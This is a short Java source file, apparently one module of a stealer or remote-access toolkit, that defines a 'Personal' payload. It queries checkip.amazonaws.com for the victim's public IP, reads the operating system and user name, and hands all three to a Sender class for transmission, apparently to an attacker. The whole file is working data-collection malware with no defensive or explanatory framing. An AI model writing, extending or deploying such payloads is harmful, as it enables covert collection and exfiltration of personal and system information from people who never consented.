package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.Message;

import java.net.URL;
import java.util.Scanner;

public final class Personal implements Payload
{
    @Override
    public void execute() throws Exception
    {
        String ip = new Scanner(new URL("http://checkip.amazonaws.com").openStream(), "UTF-8").useDelimiter("\\A").next();

        Sender.send(new Message.Builder("Personal")
                .addField("IP", ip, true)
                .addField("OS", System.getProperty("os.name"), true)
                .addField("Name", System.getProperty("user.name"), true)
                .build());
    }
}
